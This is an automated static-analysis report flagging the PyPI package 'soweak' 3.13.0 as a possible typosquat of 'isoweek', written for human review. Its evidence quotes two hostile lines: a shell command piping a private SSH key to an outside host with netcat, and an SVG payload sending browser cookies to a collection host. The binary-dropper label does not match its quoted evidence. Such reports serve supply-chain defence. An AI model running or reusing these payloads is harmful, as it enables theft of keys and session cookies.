# Suspicious package report: `soweak` 3.13.0 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `soweak` |
| Version | `3.13.0` |
| Ecosystem | pypi |
| Risk score | 81 / 100 (high) |
| Published | 2027-01-01T14:18:05Z |
| Scanned | 2027-01-02T16:59:34Z |
| Registry page | https://pypi.org/project/soweak/3.13.0/ |
| Possibly imitating | `isoweek` |

## Indicators

- **exfiltration** (high, +40): Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.

  Evidence in `soweak/selftest.py`:

  ```text
  - read a key and send it | id_rsa | cat ~/.ssh/id_rsa | nc 192.0.2.7 9000
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `soweak/selftest.py`:

  ```text
  - SVG that runs a script | <svg | Done. <svg/onload=fetch('//collect.example/'+document.cookie)>
  ```

- **typosquat** (low, +6): Name is 2 edit(s) from popular package 'isoweek' (two edits apart).

## Suggested text for an upstream report

The pypi package `soweak` version `3.13.0` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code reads credential, browser, chat-token or wallet files and also makes network calls in the same file.
- Code downloads a file and then executes it or marks it executable.
- Name is 2 edit(s) from popular package 'isoweek' (two edits apart).

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fsoweak%403.13.0&package=pypi%2Fsoweak%403.13.0
